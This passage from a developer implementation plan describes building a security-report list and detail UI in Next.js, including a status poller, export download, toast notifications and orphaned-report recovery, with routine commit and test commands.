    createReport.mutate(data);
    setDialogOpen(false);
  }, [createReport]);

  const handleRedo = useCallback((report: { repoName: string; repoUrl: string; isExternal: boolean; preset: string; selectedTests: string }) => {
    createReport.mutate({
      repoName: report.repoName,
      repoUrl: report.repoUrl,
      isExternal: report.isExternal,
      preset: report.preset,
      selectedTests: JSON.parse(report.selectedTests),
    });
  }, [createReport]);

  return (
    <>
      <ReportList
        reports={reports}
        filters={filters}
        onFiltersChange={setFilters}
        onNewReport={() => setDialogOpen(true)}
        onRedo={handleRedo}
        stalenessDays={stalenessDays}
        isLoading={isLoading}
      />
      <NewReportDialog
        open={dialogOpen}
        onClose={() => setDialogOpen(false)}
        onSubmit={handleSubmit}
        defaultPreset={defaultPreset}
      />
      {/* Render a poller sub-component for each in-progress report */}
      {inProgressIds.map((id: string) => (
        <ReportStatusPoller
          key={id}
          reportId={id}
          repoName={reports.find((r: { id: string }) => r.id === id)?.repoName || ""}
          onComplete={handleReportComplete}
        />
      ))}
    </>
  );
}
```

Note on polling: Each in-progress report gets a `ReportStatusPoller` sub-component (a simple component that calls `useReportStatus` and triggers `onComplete` when status transitions). This avoids the hooks-called-conditionally problem — each poller is a separate component instance that mounts/unmounts as reports enter/leave in-progress state.

Create `src/components/security/report-status-poller.tsx` (small helper):

```typescript
"use client";
import { useEffect, useRef } from "react";
import { useReportStatus } from "@/hooks/use-security-reports";

interface Props {
  reportId: string;
  repoName: string;
  onComplete: (id: string, repoName: string, success: boolean) => void;
}

export function ReportStatusPoller({ reportId, repoName, onComplete }: Props) {
  const { data } = useReportStatus(reportId, true);
  const notified = useRef(false);

  useEffect(() => {
    if (!data || notified.current) return;
    if (data.status === "completed") {
      notified.current = true;
      onComplete(reportId, repoName, true);
    } else if (data.status === "failed") {
      notified.current = true;
      onComplete(reportId, repoName, false);
    }
  }, [data, reportId, repoName, onComplete]);

  return null; // Renders nothing — polling only
}
```

- [ ] **Step 3: Update server page component**

Replace `src/app/(dashboard)/security/page.tsx` content:

```typescript
import { auth } from "@/lib/auth";
import { SecurityReportsClient } from "./security-reports-client";

export default async function SecurityPage() {
  const session = await auth();
  if (!session?.user?.id) {
    // Return login prompt matching existing app pattern
  }
  return <SecurityReportsClient />;
}
```

- [ ] **Step 4: Delete old security dashboard files**

Delete `src/app/(dashboard)/security/security-dashboard-client.tsx` and `src/components/security/security-dashboard.tsx`.

- [ ] **Step 5: Verify page works end-to-end**

Run dev server, navigate to `/security`. Verify:
- Empty state shows initially
- "+ New Report" button opens dialog
- Creating a report shows in-progress card
- Filters and search work
- Cards link to detail view

- [ ] **Step 6: Commit**

```bash
git rm src/app/(dashboard)/security/security-dashboard-client.tsx
git rm src/components/security/security-dashboard.tsx
git add src/app/(dashboard)/security/ src/components/security/report-list.tsx src/components/security/report-status-poller.tsx
git commit -m "feat(security): replace security dashboard with reports list page"
```

---

## Chunk 6: UI — Report Detail View

### Task 19: Finding Item Component

**Files:**
- Create: `src/components/security/finding-item.tsx`

- [ ] **Step 1: Implement finding item**

Renders a single finding:
- Severity tag (colored badge: red/orange/yellow/green/blue)
- Message text
- File:line reference (monospace, linked style)
- Code snippet in dark code block with line numbers, offending line highlighted
- Remediation text with lightbulb prefix

Props: `{ finding: Finding }`

- [ ] **Step 2: Verify component renders in dev mode**

Import in a test page or Storybook. Pass mock findings: one with code snippet + line highlight, one without code snippet, one with remediation text. Verify rendering looks correct.

- [ ] **Step 3: Commit**

```bash
git add src/components/security/finding-item.tsx
git commit -m "feat(security): add finding item component with code snippet display"
```

---

### Task 20: Report Detail Component

**Files:**
- Create: `src/components/security/report-detail.tsx`

- [ ] **Step 1: Implement report detail**

Takes full report data. Renders:

**Header section:**
- Back link (Next.js Link to `/security`)
- Re-run button (calls `onRerun` prop)
- Export dropdown (Button with dropdown showing PDF/DOCX/Markdown options). Download mechanism: use `fetch()` to get the blob, then create a temporary `<a>` element with `URL.createObjectURL(blob)` and trigger `.click()`. This handles binary formats (PDF/DOCX) correctly. Example:
  ```typescript
  async function downloadExport(reportId: string, format: string, repoName: string) {
    const res = await fetch(`/api/security/reports/${reportId}/export?format=${format}`);
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `${repoName.replace("/", "-")}-security-report.${format === "md" ? "md" : format}`;
    a.click();
    URL.revokeObjectURL(url);
  }
  ```
- Traffic light + repo name + metadata row (preset, date, duration, commit)
- Large score display

**Executive summary card:**
- 5 severity count tiles in a grid
- Tests passed/failed progress bar
- Recommendation badge with rationale

**Severity filter bar:**
- Toggle buttons for each severity, active state styled, filters findings across all categories

**Expandable test categories:**
- Groups findings by `testId`
- Each group: collapsible accordion (useState for expanded state)
- Header: icon (from SCAN_TESTS), test name, severity badges, PASS/FAIL badge
- Body: list of `FindingItem` components, filtered by active severity filters

- [ ] **Step 2: Commit**

```bash
git add src/components/security/report-detail.tsx
git commit -m "feat(security): add report detail component with expandable test categories"
```

---

### Task 21: Report Detail Page

**Files:**
- Create: `src/app/(dashboard)/security/reports/[id]/page.tsx`
- Create: `src/app/(dashboard)/security/reports/[id]/report-detail-client.tsx`

- [ ] **Step 1: Implement client component**

`report-detail-client.tsx`:
- Uses `useSecurityReport(id)` hook to fetch report
- Uses `useCreateReport` mutation for re-run (creates new report with same config)
- Loading state with spinner
- Error state with message
- Renders `ReportDetail` component with report data

- [ ] **Step 2: Implement server page**

`page.tsx`:
```typescript
import { auth } from "@/lib/auth";
import { ReportDetailClient } from "./report-detail-client";

export default async function ReportDetailPage({ params }: { params: Promise<{ id: string }> }) {
  const session = await auth();
  if (!session?.user?.id) { /* login prompt */ }
  const { id } = await params;
  return <ReportDetailClient reportId={id} />;
}
```

- [ ] **Step 3: Verify detail page works end-to-end**

Navigate to a completed report from the list. Verify:
- Executive summary shows correct data
- Severity filter toggles work
- Test categories expand/collapse
- Findings show code snippets
- Export dropdown triggers download
- Re-run button creates new report and navigates back to list
- Back link works

- [ ] **Step 4: Commit**

```bash
git add src/app/(dashboard)/security/reports/
git commit -m "feat(security): add report detail page with drill-down view"
```

---

## Chunk 7: Integration and Polish

### Task 22: Toast Notification on Report Completion

**Files:**
- Modify: `src/app/(dashboard)/security/security-reports-client.tsx`

- [ ] **Step 1: Add completion polling and toast**

In the security reports client component, add logic to:
1. Track which reports are in progress (status "pending" or "running")
2. For each in-progress report, use `useReportStatus` with polling enabled
3. When a polled report transitions to "completed", call `showToast({ type: "success", message: "Security report for {repoName} is complete" })`
4. When a polled report transitions to "failed", call `showToast({ type: "error", message: "Security report for {repoName} failed" })`
5. Invalidate the reports list query to refresh card display

- [ ] **Step 2: Verify toast appears**

Create a report, wait for completion, verify toast notification appears.

- [ ] **Step 3: Commit**

```bash
git add src/app/(dashboard)/security/security-reports-client.tsx
git commit -m "feat(security): add toast notifications on report completion"
```

---

### Task 23: Orphan Report Recovery

**Files:**
- Create: `src/lib/security/recover-orphans.ts`
- Modify: `src/app/api/security/reports/route.ts`

- [ ] **Step 1: Implement orphan recovery function**

Create `src/lib/security/recover-orphans.ts`:

```typescript
import { prisma } from "@/lib/prisma";

const ORPHAN_THRESHOLD_MS = 30 * 60 * 1000; // 30 minutes

let lastRecoveryCheck = 0;
const RECOVERY_DEBOUNCE_MS = 5 * 60 * 1000; // Only check every 5 minutes

export async function recoverOrphanedReports(): Promise<number> {
  const now = Date.now();
  if (now - lastRecoveryCheck < RECOVERY_DEBOUNCE_MS) return 0;
  lastRecoveryCheck = now;

  const cutoff = new Date(now - ORPHAN_THRESHOLD_MS);
  const result = await prisma.securityReport.updateMany({
    where: {
      status: { in: ["pending", "running"] },
      updatedAt: { lt: cutoff },
    },
    data: {
      status: "failed",
      recommendationReason: "Report was orphaned — server may have restarted during scan. Please re-run.",
    },
  });
  return result.count;
}
```

- [ ] **Step 2: Call recovery on GET reports**

In `src/app/api/security/reports/route.ts`, at the top of the GET handler (after auth check), call:

```typescript
await recoverOrphanedReports();
```

This runs lazily on each list fetch, recovering any orphaned reports.

- [ ] **Step 3: Commit**

```bash
git add src/lib/security/recover-orphans.ts src/app/api/security/reports/route.ts
git commit -m "feat(security): add orphan report recovery on list fetch"
```

---

### Task 24: Run Full Test Suite

- [ ] **Step 1: Run all tests**

Run: `npx vitest run`

Expected: All tests pass, including existing tests and all new security tests.

- [ ] **Step 2: Run type check**

Run: `npx tsc --noEmit`

Expected: No type errors.

- [ ] **Step 3: Run linter**

Run: `npx eslint src/lib/security/ src/components/security/ src/app/api/security/ src/hooks/use-security-reports.ts`

Expected: No lint errors.

- [ ] **Step 4: Fix any issues found**

If any tests, type errors, or lint errors exist, fix them.

- [ ] **Step 5: Final commit**

```bash
git add src/lib/security/ src/components/security/ src/app/api/security/ src/hooks/use-security-reports.ts src/app/(dashboard)/security/
git commit -m "chore(security): fix any remaining test/type/lint issues"
```
